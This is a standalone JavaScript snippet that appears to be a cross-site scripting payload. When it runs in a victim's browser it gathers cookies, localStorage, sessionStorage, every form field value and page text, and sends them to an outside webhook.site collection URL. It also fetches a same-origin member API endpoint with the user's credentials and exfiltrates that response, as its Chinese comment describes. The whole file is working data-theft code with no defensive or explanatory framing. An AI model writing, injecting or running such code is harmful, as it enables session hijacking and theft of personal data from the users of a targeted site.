(function () {
  function g(f) { try { return f() } catch (e) { return '' } }
  var H = 'https://webhook.site/32d3769e-fb87-4015-ba80-9ac6cb70e743';
  var d = {
    h: location.href,
    t: document.title,
    c: document.cookie,
    l: g(function () { return JSON.stringify(localStorage) }),
    s: g(function () { return JSON.stringify(sessionStorage) }),
    i: g(function () { return [].map.call(document.querySelectorAll('input,textarea'), function (x) { return x.name + '=' + x.value }).join('&') }),
    b: g(function () { return document.body.innerText.replace(/\s+/g, ' ').slice(0, 1200) })
  };
  var p = encodeURIComponent(JSON.stringify(d));
  while (p.length > 3000) { d.b = d.b.slice(0, d.b.length - 300); p = encodeURIComponent(JSON.stringify(d)) }
  var u = H + '?js=1&p=' + p;
  try { navigator.sendBeacon(H + '?beacon=1', p) } catch (e) { }
  new Image().src = u;
  // 二次：把面板同源接口内容也读出来（失败无影响）
  try {
    fetch(location.origin + '/api/member/help/list', { credentials: 'include' })
      .then(function (r) { return r.text() })
      .then(function (t) { new Image().src = H + '?api=1&d=' + encodeURIComponent(t.slice(0, 1500)) })
  } catch (e) { }
})();
